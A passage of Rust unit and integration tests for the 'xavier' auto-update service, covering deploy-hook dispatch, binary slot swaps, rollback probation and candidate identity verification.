        let extensions = parse_pathext(".EXE;.CMD;.BAT;.COM");
        let dirs = vec![dir.path().to_path_buf()];
        assert_eq!(
            find_bare_program_in_path_dirs("deploy-hook", &dirs, &extensions),
            None
        );
        assert_eq!(
            find_bare_program_in_path_dirs("deploy-hook", &[], &extensions),
            None
        );
    }

    use super::*;
    use std::ffi::OsString;
    use std::fs;
    #[cfg(unix)]
    use std::os::unix::fs::PermissionsExt;

    static TEST_ENV_LOCK: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

    struct EnvVarGuard {
        saved: Vec<(String, Option<OsString>)>,
    }

    impl EnvVarGuard {
        fn new() -> Self {
            Self { saved: Vec::new() }
        }

        fn set(&mut self, key: &str, value: impl AsRef<std::ffi::OsStr>) {
            if !self.saved.iter().any(|(k, _)| k == key) {
                self.saved.push((key.to_string(), std::env::var_os(key)));
            }
            std::env::set_var(key, value);
        }

        fn remove(&mut self, key: &str) {
            if !self.saved.iter().any(|(k, _)| k == key) {
                self.saved.push((key.to_string(), std::env::var_os(key)));
            }
            std::env::remove_var(key);
        }
    }

    impl Drop for EnvVarGuard {
        fn drop(&mut self) {
            for (key, prev) in self.saved.drain(..).rev() {
                match prev {
                    Some(val) => std::env::set_var(&key, val),
                    None => std::env::remove_var(&key),
                }
            }
        }
    }

    #[test]
    fn test_parse_improvements() {
        let msg = "feat(ui): responsive configuration panel\n\n- Unified 15 settings into 4 categories\n- Responsive pill bar for smartphones\n- Playwright E2E multi-device verified";
        let (title, improvements) = parse_improvements(msg);

        assert_eq!(title, "feat(ui): responsive configuration panel");
        assert_eq!(improvements.len(), 3);
        assert_eq!(improvements[0], "Unified 15 settings into 4 categories");
        assert_eq!(improvements[1], "Responsive pill bar for smartphones");
        assert_eq!(improvements[2], "Playwright E2E multi-device verified");
    }

    #[test]
    fn test_compare_versions() {
        let service = AutoUpdateService::with_current_version("0.2.19");
        assert_eq!(
            service.compare_versions("v0.2.20"),
            UpdateStatus::UpdateAvailable {
                current_version: "0.2.19".to_string(),
                latest_version: "v0.2.20".to_string(),
                release_url: String::new(),
            }
        );
        assert_eq!(
            service.compare_versions("0.2.19"),
            UpdateStatus::UpToDate {
                current_version: "0.2.19".to_string(),
                latest_version: "0.2.19".to_string(),
            }
        );
    }

    #[tokio::test]
    async fn test_apply_silent_update_without_hook_reports_detected_not_applied() {
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_CANDIDATE_PATH");
        env.remove("XAVIER_UPDATE_HOOK");

        let commit = MainCommitInfo {
            sha: "fe4125ca7abcdef1234567890".to_string(),
            short_sha: "fe4125c".to_string(),
            title: "feat(ui): responsive configuration panel".to_string(),
            improvements: vec![
                "Unified 15 settings into 4 categories".to_string(),
                "Responsive pill bar for smartphones".to_string(),
            ],
            commit_url:
                "https://github.com/southwest-ai-labs/xavier/commit/fe4125ca7abcdef1234567890"
                    .to_string(),
            author: "SWAL Team".to_string(),
            date: "2026-11-08T19:00:00Z".to_string(),
        };

        let service = AutoUpdateService::with_current_version("0.2.20");
        let report = service.apply_silent_update(&commit).await.unwrap();

        // #4264 legacy truthfulness: with no hook and no candidate nothing
        // was installed, so the report must not claim applied, must not
        // send a success notification, and must not record the SHA (which
        // would suppress future detection).
        assert!(!report.applied);
        assert!(!report.hook_dispatched);
        assert_eq!(report.status, "detected_no_hook");
        assert_eq!(report.current_sha, "fe4125ca7abcdef1234567890");
        assert_eq!(report.title, "feat(ui): responsive configuration panel");
        assert!(!report.notification_sent);
        assert_eq!(
            report.commit_url,
            "https://github.com/southwest-ai-labs/xavier/commit/fe4125ca7abcdef1234567890"
        );
        assert!(
            !temp_dir.path().join(".last_main_sha").exists(),
            "the SHA must not be recorded when nothing was installed"
        );
    }

    #[tokio::test]
    async fn a_hook_that_cannot_start_does_not_record_the_sha_as_applied() {
        // Wiring test for the incident: apply_silent_update must fail before
        // saving the last-known SHA when the hook cannot start, so the next tick
        // retries instead of reporting a silent update that never ran.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_CANDIDATE_PATH");

        let hook = temp_dir.path().join("deploy.sh");
        std::fs::write(&hook, "#!/bin/sh\nexit 0\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o644)).unwrap();
        }
        env.set("XAVIER_UPDATE_HOOK", hook.display().to_string());

        let commit = MainCommitInfo {
            sha: "deadbeefcafebabe1234567890".to_string(),
            short_sha: "deadbee".to_string(),
            title: "test: a hook that cannot start".to_string(),
            improvements: Vec::new(),
            commit_url: "https://github.com/southwest-ai-labs/xavier/commit/deadbeef".to_string(),
            author: "test".to_string(),
            date: "2026-12-09T00:00:00Z".to_string(),
        };
        let service = AutoUpdateService::with_current_version("0.2.27");
        let err = service
            .apply_silent_update(&commit)
            .await
            .expect_err("a hook that cannot start must not be reported as applied");
        assert!(
            err.to_string().contains("was not applied"),
            "unexpected error: {err}"
        );
        assert!(
            !temp_dir.path().join(".last_main_sha").exists(),
            "the last-known SHA must not advance when the update did not run"
        );
    }

    /// An executable hook script for this platform.
    fn write_hook(dir: &std::path::Path, body: &str) -> std::path::PathBuf {
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let hook = dir.join("deploy.sh");
            std::fs::write(&hook, format!("#!/bin/sh\n{body}\n")).unwrap();
            std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();
            hook
        }
        #[cfg(not(unix))]
        {
            let hook = dir.join("deploy.cmd");
            std::fs::write(&hook, format!("@echo off\r\n{body}\r\n")).unwrap();
            hook
        }
    }

    #[tokio::test]
    async fn a_dispatched_hook_is_reported_dispatched_never_applied() {
        // #4264 H1: a hook that merely started is not a deploy that succeeded.
        // The detached hook may still fail its build/install/health gate, so
        // the report must say hook_dispatched with applied=false and send no
        // premature success notification.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_CANDIDATE_PATH");

        let hook = write_hook(temp_dir.path(), "exit 0");
        env.set("XAVIER_UPDATE_HOOK", hook.display().to_string());

        let commit = MainCommitInfo {
            sha: "abc1234deadbeefcafe1234567890abc1234".to_string(),
            short_sha: "abc1234".to_string(),
            title: "test: dispatched hook".to_string(),
            improvements: Vec::new(),
            commit_url: "https://github.com/southwest-ai-labs/xavier/commit/abc1234".to_string(),
            author: "test".to_string(),
            date: "2026-12-10T00:00:00Z".to_string(),
        };
        let service = AutoUpdateService::with_current_version("0.2.27");
        let report = service.apply_silent_update(&commit).await.unwrap();

        assert!(!report.applied, "hook start must never report applied");
        assert!(report.hook_dispatched);
        assert_eq!(report.status, "hook_dispatched");
        assert!(!report.notification_sent);
        assert_eq!(report.current_sha, commit.sha);
        // Anti-redispatch guard only: the SHA is recorded so the startup
        // check does not re-dispatch while the detached deploy runs.
        assert_eq!(
            std::fs::read_to_string(temp_dir.path().join(".last_main_sha")).unwrap(),
            commit.sha
        );
    }

    #[tokio::test]
    async fn a_bad_hook_fails_preflight_before_any_slot_swap() {
        // #4264 M2: with a candidate path configured, an unstartable hook
        // must fail before canary/seed/slot swap/Sentinel probation, so a
        // retry tick cannot overwrite the slot a rollback would restore.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());

        // Candidate that would pass the canary and swap if pre-flight ran late.
        let candidate = temp_dir.path().join("candidate.sh");
        std::fs::write(&candidate, "#!/bin/sh\necho 'xavier 0.2.28'\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&candidate, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        env.set(
            "XAVIER_UPDATE_CANDIDATE_PATH",
            candidate.display().to_string(),
        );

        let hook = temp_dir.path().join("deploy.sh");
        std::fs::write(&hook, "#!/bin/sh\nexit 0\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o644)).unwrap();
        }
        // Windows has no execute bit, so there the unstartable hook is a missing one.
        #[cfg(not(unix))]
        std::fs::remove_file(&hook).unwrap();
        env.set("XAVIER_UPDATE_HOOK", hook.display().to_string());

        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let candidate_slot_path = slot_mgr.slot_binary_path(BinarySlot::SlotB);
        let sentinel_state = temp_dir.path().join("sentinel.json");
        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: sentinel_state.clone(),
            ..SentinelConfig::default()
        });
        let service =
            AutoUpdateService::with_current_version("0.2.27").with_resilience(slot_mgr, sentinel);

        let commit = MainCommitInfo {
            sha: "def5678deadbeefcafe1234567890abc1234".to_string(),
            short_sha: "def5678".to_string(),
            title: "test: preflight before swap".to_string(),
            improvements: Vec::new(),
            commit_url: "https://github.com/southwest-ai-labs/xavier/commit/def5678".to_string(),
            author: "test".to_string(),
            date: "2026-12-10T00:00:00Z".to_string(),
        };
        let err = service
            .apply_silent_update(&commit)
            .await
            .expect_err("an unstartable hook must fail before any slot swap");
        assert!(
            err.to_string().contains("preflight failed"),
            "unexpected error: {err}"
        );
        assert!(
            err.to_string().contains("was not applied"),
            "unexpected error: {err}"
        );
        assert!(
            !candidate_slot_path.exists(),
            "pre-flight failure must not swap into the candidate slot"
        );
        assert!(
            !sentinel_state.exists(),
            "pre-flight failure must not arm Sentinel probation"
        );
    }

    #[tokio::test]
    async fn a_hook_launch_failure_after_swap_restores_previous_slot() {
        // #4264 H1: metadata pre-flight passes an executable hook whose
        // shebang interpreter does not exist; launch then fails AFTER the
        // slot swap + probation. The pre-launch state must be restored:
        // previous slot active again, probation cancelled (not InProbation,
        // no failure punishment), previous binary intact.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_EXIT_ON_SWAP");
        env.remove("XAVIER_UPDATE_CHANNEL");

        let candidate = temp_dir.path().join("candidate.sh");
        std::fs::write(&candidate, "#!/bin/sh\necho 'xavier 0.2.28'\n").unwrap();
        // Windows cannot run a script as a binary: any executable that answers
        // `--version` passes the canary check.
        #[cfg(not(unix))]
        std::fs::copy(r"C:\Windows\System32\curl.exe", &candidate).unwrap();
        let hook = temp_dir.path().join("deploy.sh");
        std::fs::write(&hook, "#!/nonexistent/xavier-test-interpreter\nexit 0\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&candidate, std::fs::Permissions::from_mode(0o755)).unwrap();
            std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        env.set(
            "XAVIER_UPDATE_CANDIDATE_PATH",
            candidate.display().to_string(),
        );
        env.set("XAVIER_UPDATE_HOOK", hook.display().to_string());

        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let slot_a_bin = slot_mgr.slot_binary_path(BinarySlot::SlotA);
        let v1_bytes = b"#!/bin/sh\necho 'xavier v0.2.20'\n";
        fs::write(&slot_a_bin, v1_bytes).unwrap();
        #[cfg(unix)]
        fs::set_permissions(&slot_a_bin, fs::Permissions::from_mode(0o755)).unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink(&slot_a_bin, slot_mgr.active_binary_path()).unwrap();
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);

        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            ..SentinelConfig::default()
        });
        let service = AutoUpdateService::with_current_version("0.2.27")
            .with_resilience(slot_mgr.clone(), sentinel.clone());

        let commit = MainCommitInfo {
            sha: "0123456789abcdef0123456789abcdef01234567".to_string(),
            short_sha: "0123456".to_string(),
            title: "test: launch failure restores slot".to_string(),
            improvements: Vec::new(),
            commit_url: "https://github.com/southwest-ai-labs/xavier/commit/0123456".to_string(),
            author: "test".to_string(),
            date: "2026-12-10T00:00:00Z".to_string(),
        };
        let err = service
            .apply_silent_update(&commit)
            .await
            .expect_err("a hook that cannot launch must fail the update");
        assert!(
            err.to_string().contains("was not applied"),
            "unexpected error: {err}"
        );
        assert_eq!(
            slot_mgr.detect_active_slot().unwrap(),
            BinarySlot::SlotA,
            "previous slot must be active again after launch failure"
        );
        assert_eq!(
            fs::read(&slot_a_bin).unwrap(),
            v1_bytes,
            "previous binary must be intact"
        );
        let state = sentinel.load_state();
        assert_ne!(
            state.status,
            SentinelStatus::InProbation,
            "probation must be cancelled, not left armed"
        );
        assert_eq!(state.status, SentinelStatus::Idle);
        assert_eq!(
            state.consecutive_failures, 0,
            "launch failure cancels without failure punishment"
        );
    }

    #[tokio::test]
    async fn health_gate_rolls_back_when_identity_mismatch_despite_healthy_probe() {
        // #4264 H2: HTTP 200 from the previous binary must not commit the
        // candidate. Healthy probe + failed identity -> rollback.
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let slot_a_bin = slot_mgr.slot_binary_path(BinarySlot::SlotA);
        fs::write(&slot_a_bin, b"#!/bin/sh\necho 'xavier v0.2.20'\n").unwrap();
        #[cfg(unix)]
        fs::set_permissions(&slot_a_bin, fs::Permissions::from_mode(0o755)).unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink(&slot_a_bin, slot_mgr.active_binary_path()).unwrap();
        let staged = slot_mgr
            .stage_binary(b"#!/bin/sh\necho 'xavier v0.2.21'\n", None)
            .unwrap();
        slot_mgr.atomic_swap(&staged, BinarySlot::SlotB).unwrap();
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotB);

        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            health_gate_duration: Duration::from_secs(2),
            poll_interval: Duration::from_millis(25),
            max_consecutive_failures: 3,
            quarantine_duration: Duration::from_secs(3600),
        });
        sentinel
            .start_probation("candidate_sha", "previous_sha", "slot_b", "slot_a")
            .unwrap();

        let decision = sentinel
            .supervise_health_gate(&slot_mgr, || async { Ok(true) }, || false)
            .await
            .unwrap();
        assert!(
            matches!(decision, HealthGateDecision::RolledBack { .. }),
            "identity mismatch must not commit, got {decision:?}"
        );
        assert_eq!(sentinel.load_state().status, SentinelStatus::RolledBack);
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);
    }

    #[test]
    fn candidate_identity_requires_exe_stamp_or_newer_version() {
        // #4264 H2 composite identity: exe==candidate slot, stamp==candidate
        // SHA (git mode), or running version==tag and != previous (release).
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let slot_b_path = slot_mgr.slot_binary_path(BinarySlot::SlotB);
        let other_exe = temp_dir.path().join("elsewhere/xavier");
        std::fs::create_dir_all(other_exe.parent().unwrap()).unwrap();
        std::fs::write(&other_exe, b"installed candidate bytes").unwrap();
        let other_exe_hash = sha256_hex_of_file(&other_exe).unwrap();

        // 1. Running exe is the candidate slot binary.
        assert!(candidate_identity_confirmed_with(
            Some(&slot_b_path),
            Some(BinarySlot::SlotB),
            &slot_mgr,
            "v0.2.25",
            "0.2.24",
            "0.2.24",
            None,
        ));
        // 2. Git mode: stamp binds candidate SHA to the running exe bytes.
        assert!(candidate_identity_confirmed_with(
            Some(&other_exe),
            Some(BinarySlot::SlotB),
            &slot_mgr,
            "0123456789abcdef0123456789abcdef01234567",
            "",
            "0.2.27",
            Some((
                "0123456789abcdef0123456789abcdef01234567",
                other_exe_hash.as_str(),
            )),
        ));
        // 2b. Stamp SHA matches but exe bytes hash does not -> no (#4264 H2a-2).
        assert!(!candidate_identity_confirmed_with(
            Some(&other_exe),
            Some(BinarySlot::SlotB),
            &slot_mgr,
            "0123456789abcdef0123456789abcdef01234567",
            "",
            "0.2.27",
            Some((
                "0123456789abcdef0123456789abcdef01234567",
                "0000000000000000000000000000000000000000000000000000000000000000",
            )),
        ));
        // 3. Release mode: running version is the candidate tag, not the previous.
        assert!(candidate_identity_confirmed_with(
            Some(&other_exe),
            Some(BinarySlot::SlotB),
            &slot_mgr,
            "v0.2.25",
            "0.2.24",
            "0.2.25",
            None,
        ));
        // Old binary still serving: version == previous, stamp stale -> no.
        assert!(!candidate_identity_confirmed_with(
            Some(&other_exe),
            Some(BinarySlot::SlotB),
            &slot_mgr,
            "v0.2.25",
            "0.2.24",
            "0.2.24",
            Some((
                "someolder01010101010101010101010101010101",
                "1111111111111111111111111111111111111111111111111111111111111111",
            )),
        ));
        // Git candidate, stamp mismatch, unrelated exe/version -> no.
        assert!(!candidate_identity_confirmed_with(
            Some(&other_exe),
            Some(BinarySlot::SlotB),
            &slot_mgr,
            "abcdefabcdefabcdefabcdefabcdefabcdefabcd",
            "",
            "0.2.27",
            Some((
                "0123456789abcdef0123456789abcdef01234567",
                other_exe_hash.as_str(),
            )),
        ));
        // Strict version branch (#4264 H2a): qualifiers and extra segments
        // never confirm a release candidate.
        assert!(!candidate_identity_confirmed_with(
            Some(&other_exe),
            Some(BinarySlot::SlotB),
            &slot_mgr,
            "v0.2.25",
            "0.2.24",
            "0.2.25-dev",
            None,
        ));
        assert!(!candidate_identity_confirmed_with(
            Some(&other_exe),
            Some(BinarySlot::SlotB),
            &slot_mgr,
            "v0.2.25",
            "0.2.24",
            "0.2.25.0",
            None,
        ));
    }

    #[test]
    fn candidate_identity_confirms_copy_swapped_active_bin_by_sha256() {
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        slot_mgr.ensure_dirs().unwrap();
        let slot_b_path = slot_mgr.slot_binary_path(BinarySlot::SlotB);
        let active_bin = slot_mgr.active_binary_path().to_path_buf();
        let candidate_bytes = b"copy-swapped-windows-candidate-v1";
        std::fs::write(&slot_b_path, candidate_bytes).unwrap();
        std::fs::write(&active_bin, candidate_bytes).unwrap();

        // Copy-swapped active_bin with matching bytes confirms SHA-based and
        // same-version updates even when canonical paths differ.
        assert!(candidate_identity_confirmed_with(
            Some(&active_bin),
            Some(BinarySlot::SlotB),
            &slot_mgr,
            "0123456789abcdef0123456789abcdef01234567",
            "fedcba9876543210fedcba9876543210fedcba98",
            "0.2.27",
            None,
        ));

        // Mismatched bytes in active_bin fail closed.
        std::fs::write(&active_bin, b"stale-previous-binary").unwrap();
        assert!(!candidate_identity_confirmed_with(
            Some(&active_bin),
            Some(BinarySlot::SlotB),
            &slot_mgr,
            "0123456789abcdef0123456789abcdef01234567",
            "fedcba9876543210fedcba9876543210fedcba98",
            "0.2.27",
            None,
        ));

        // Unrelated binary outside active_bin is rejected even with matching bytes.
        let elsewhere_exe = temp_dir.path().join("elsewhere/xavier");
        std::fs::create_dir_all(elsewhere_exe.parent().unwrap()).unwrap();
        std::fs::write(&elsewhere_exe, candidate_bytes).unwrap();
        assert!(!candidate_identity_confirmed_with(
            Some(&elsewhere_exe),
            Some(BinarySlot::SlotB),
            &slot_mgr,
            "0123456789abcdef0123456789abcdef01234567",
            "fedcba9876543210fedcba9876543210fedcba98",
            "0.2.27",
            None,
        ));

        // Missing/unreadable candidate or active_bin fails closed (never None == None).
        std::fs::remove_file(&slot_b_path).unwrap();
        std::fs::remove_file(&active_bin).unwrap();
        assert!(!candidate_identity_confirmed_with(
            Some(&active_bin),
            Some(BinarySlot::SlotB),
            &slot_mgr,
            "0123456789abcdef0123456789abcdef01234567",
            "fedcba9876543210fedcba9876543210fedcba98",
            "0.2.27",
            None,
        ));
    }

    #[test]
    fn build_stamp_path_with_resolves_userprofile_when_home_unset() {
        let temp_dir = tempfile::tempdir().unwrap();
        let profile_dir = temp_dir.path().join("win-profile");
        let home_dir = resolve_home_dir_from(None, Some(profile_dir.to_string_lossy().to_string()));
        assert_eq!(
            build_stamp_path_with(None, home_dir),
            profile_dir
                .join(".cache")
                .join("xavier-target")
                .join(".build-sha")
        );

        // Blank HOME also falls back to USERPROFILE.
        let home_dir = resolve_home_dir_from(
            Some("   ".to_string()),
            Some(profile_dir.to_string_lossy().to_string()),
        );
        assert_eq!(
            build_stamp_path_with(Some("  "), home_dir),
            profile_dir
                .join(".cache")
                .join("xavier-target")
                .join(".build-sha")
        );

        // Explicit XAVIER_TARGET_DIR takes precedence.
        let custom_target = temp_dir.path().join("custom-target");
        assert_eq!(
            build_stamp_path_with(
                Some(&custom_target.to_string_lossy()),
                Some(profile_dir.clone()),
            ),
            custom_target.join(".build-sha")
        );

        // Neither target_dir nor home_dir falls back to ".".
        assert_eq!(
            build_stamp_path_with(None, None),
            PathBuf::from(".")
                .join(".cache")
                .join("xavier-target")
                .join(".build-sha")
        );
    }

    #[tokio::test]
    async fn build_stamp_path_reads_userprofile_when_home_unset() {
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.remove("XAVIER_TARGET_DIR");
        env.remove("HOME");
        env.set("USERPROFILE", temp_dir.path());

        assert_eq!(
            build_stamp_path(),
            temp_dir
                .path()
                .join(".cache")
                .join("xavier-target")
                .join(".build-sha")
        );
    }

    #[tokio::test]
    async fn startup_check_without_identity_confirmation_does_not_commit() {
        // #4264 H2 at startup: probation + healthy old binary + stamp
        // mismatch -> rolled_back report, never a success commit. Identity
        // is checked before probing, so no HTTP server is needed.
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let stamp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.set("XAVIER_TARGET_DIR", stamp_dir.path());
        env.remove("XAVIER_UPDATE_HOOK");
        std::fs::write(
            stamp_dir.path().join(".build-sha"),
            "0123456789abcdef0123456789abcdef01234567\n",
        )
        .unwrap();

        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let slot_a_bin = slot_mgr.slot_binary_path(BinarySlot::SlotA);
        fs::write(&slot_a_bin, b"#!/bin/sh\necho 'xavier v0.2.20'\n").unwrap();
        #[cfg(unix)]
        fs::set_permissions(&slot_a_bin, fs::Permissions::from_mode(0o755)).unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink(&slot_a_bin, slot_mgr.active_binary_path()).unwrap();
        let staged = slot_mgr
            .stage_binary(b"#!/bin/sh\necho 'xavier v0.2.21'\n", None)
            .unwrap();
        slot_mgr.atomic_swap(&staged, BinarySlot::SlotB).unwrap();

        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            health_gate_duration: Duration::from_secs(2),
            poll_interval: Duration::from_millis(25),
            max_consecutive_failures: 3,
            quarantine_duration: Duration::from_secs(3600),
        });
        sentinel
            .start_probation(
                "abcdefabcdefabcdefabcdefabcdefabcdefabcd",
                "previoussha",
                "slot_b",
                "slot_a",
            )
            .unwrap();

        let service = AutoUpdateService::with_current_version("0.2.27")
            .with_resilience(slot_mgr.clone(), sentinel.clone());
        let report = service.run_startup_check().await.unwrap();
        assert_eq!(report.status, "rolled_back");
        assert!(!report.applied);
        assert!(!report.notification_sent);
        assert_eq!(sentinel.load_state().status, SentinelStatus::RolledBack);
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);
    }

    #[tokio::test]
    async fn silent_cycle_is_noop_while_candidate_in_probation() {
        // #4264 H2b: a periodic tick during probation must not start a new
        // update (it would swap over the last-good slot and record the
        // unverified candidate as backup).
        let _lock = TEST_ENV_LOCK.lock().await;
        let temp_dir = tempfile::tempdir().unwrap();
        let mut env = EnvVarGuard::new();
        env.set("XAVIER_DATA_DIR", temp_dir.path());
        env.remove("XAVIER_UPDATE_MODE");
        env.remove("XAVIER_UPDATE_CANDIDATE_PATH");
        env.remove("XAVIER_UPDATE_EXIT_ON_SWAP");

        let marker = temp_dir.path().join("hook-ran");
        let hook = temp_dir.path().join("deploy.sh");
        std::fs::write(&hook, format!("#!/bin/sh\ntouch {}\n", marker.display())).unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        env.set("XAVIER_UPDATE_HOOK", hook.display().to_string());

        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let slot_a_bin = slot_mgr.slot_binary_path(BinarySlot::SlotA);
        let v1_bytes = b"#!/bin/sh\necho 'xavier v0.2.20'\n";
        fs::write(&slot_a_bin, v1_bytes).unwrap();
        #[cfg(unix)]
        fs::set_permissions(&slot_a_bin, fs::Permissions::from_mode(0o755)).unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink(&slot_a_bin, slot_mgr.active_binary_path()).unwrap();

        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            ..SentinelConfig::default()
        });
        sentinel
            .start_probation("candidate-sha", "previous-sha", "slot_b", "slot_a")
            .unwrap();

        let service = AutoUpdateService::with_current_version("0.2.27")
            .with_resilience(slot_mgr.clone(), sentinel.clone());
        let report = service.run_silent_update_cycle().await.unwrap();

        assert_eq!(report.status, "probation_pending");
        assert!(!report.applied);
        assert!(!report.hook_dispatched);
        assert!(!report.notification_sent);
        assert_eq!(
            fs::read(&slot_a_bin).unwrap(),
            v1_bytes,
            "last-good slot binary must be untouched"
        );
        assert!(
            !slot_mgr.slot_binary_path(BinarySlot::SlotB).exists(),
            "no candidate staging/swap may happen during probation"
        );
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotA);
        let state = sentinel.load_state();
        assert_eq!(state.status, SentinelStatus::InProbation);
        assert_eq!(state.candidate_sha, "candidate-sha");
        assert!(
            !marker.exists(),
            "hook must not be dispatched during probation"
        );
        assert!(!temp_dir.path().join(".last_main_sha").exists());
    }

    #[test]
    fn cancel_probation_with_missing_backup_keeps_consistent_inprobation() {
        // #4264 H1c invariant: intent-first cancel whose pointer restore
        // fails (AtomicRename backup missing) returns Err and writes the
        // InProbation snapshot back, leaving (state, pointer) consistent:
        // InProbation + candidate still active, gate retains authority.
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier")
            .unwrap()
            .with_swap_mode(SwapMode::AtomicRename);
        let candidate_bytes = b"candidate-binary-bytes";
        fs::write(slot_mgr.active_binary_path(), candidate_bytes).unwrap();
        assert!(!slot_mgr.backup_binary_path().exists());
        // AtomicRename detection reads the marker: pointer is on candidate.
        fs::write(slot_mgr.active_slot_marker(), "slot_b").unwrap();
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotB);

        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: temp_dir.path().join("sentinel.json"),
            ..SentinelConfig::default()
        });
        sentinel
            .start_probation("candidate-sha", "previous-sha", "slot_b", "slot_a")
            .unwrap();

        let err = sentinel
            .cancel_probation(&slot_mgr, "hook launch failed")
            .expect_err("missing backup must fail the restore");
        assert!(
            err.to_string().contains("restore previous slot"),
            "unexpected error: {err}"
        );
        assert_eq!(
            sentinel.load_state().status,
            SentinelStatus::InProbation,
            "state must be restored to InProbation when the pointer restore fails"
        );
        assert_eq!(
            fs::read(slot_mgr.active_binary_path()).unwrap(),
            candidate_bytes,
            "active binary must be untouched when the restore fails"
        );
    }

    #[cfg(unix)]
    #[test]
    fn cancel_probation_intent_write_failure_leaves_pointer_unchanged() {
        // #4264 H1c invariant: with the sentinel state dir read-only, the
        // intent write fails FIRST, before any pointer mutation, so the
        // pair stays consistent (InProbation + candidate active). With
        // rollback-first ordering this would split-brain (pointer restored
        // to previous while state still says InProbation).
        let temp_dir = tempfile::tempdir().unwrap();
        let slot_mgr = SlotManager::new(temp_dir.path(), "xavier").unwrap();
        let slot_a_bin = slot_mgr.slot_binary_path(BinarySlot::SlotA);
        fs::write(&slot_a_bin, b"#!/bin/sh\necho 'xavier v0.2.20'\n").unwrap();
        fs::set_permissions(&slot_a_bin, fs::Permissions::from_mode(0o755)).unwrap();
        std::os::unix::fs::symlink(&slot_a_bin, slot_mgr.active_binary_path()).unwrap();
        let staged = slot_mgr
            .stage_binary(b"#!/bin/sh\necho 'xavier v0.2.21'\n", None)
            .unwrap();
        slot_mgr.atomic_swap(&staged, BinarySlot::SlotB).unwrap();
        assert_eq!(slot_mgr.detect_active_slot().unwrap(), BinarySlot::SlotB);

        let sentinel_dir = temp_dir.path().join("sentinel-dir");
        std::fs::create_dir_all(&sentinel_dir).unwrap();
        let sentinel = RollbackSentinel::with_config(SentinelConfig {
            state_file: sentinel_dir.join("sentinel.json"),
            ..SentinelConfig::default()
        });
        sentinel
            .start_probation("candidate-sha", "previous-sha", "slot_b", "slot_a")
            .unwrap();

        std::fs::set_permissions(&sentinel_dir, fs::Permissions::from_mode(0o555)).unwrap();
        let result = sentinel.cancel_probation(&slot_mgr, "hook launch failed");
        std::fs::set_permissions(&sentinel_dir, fs::Permissions::from_mode(0o755)).unwrap();

        assert!(result.is_err(), "intent write must fail on read-only dir");
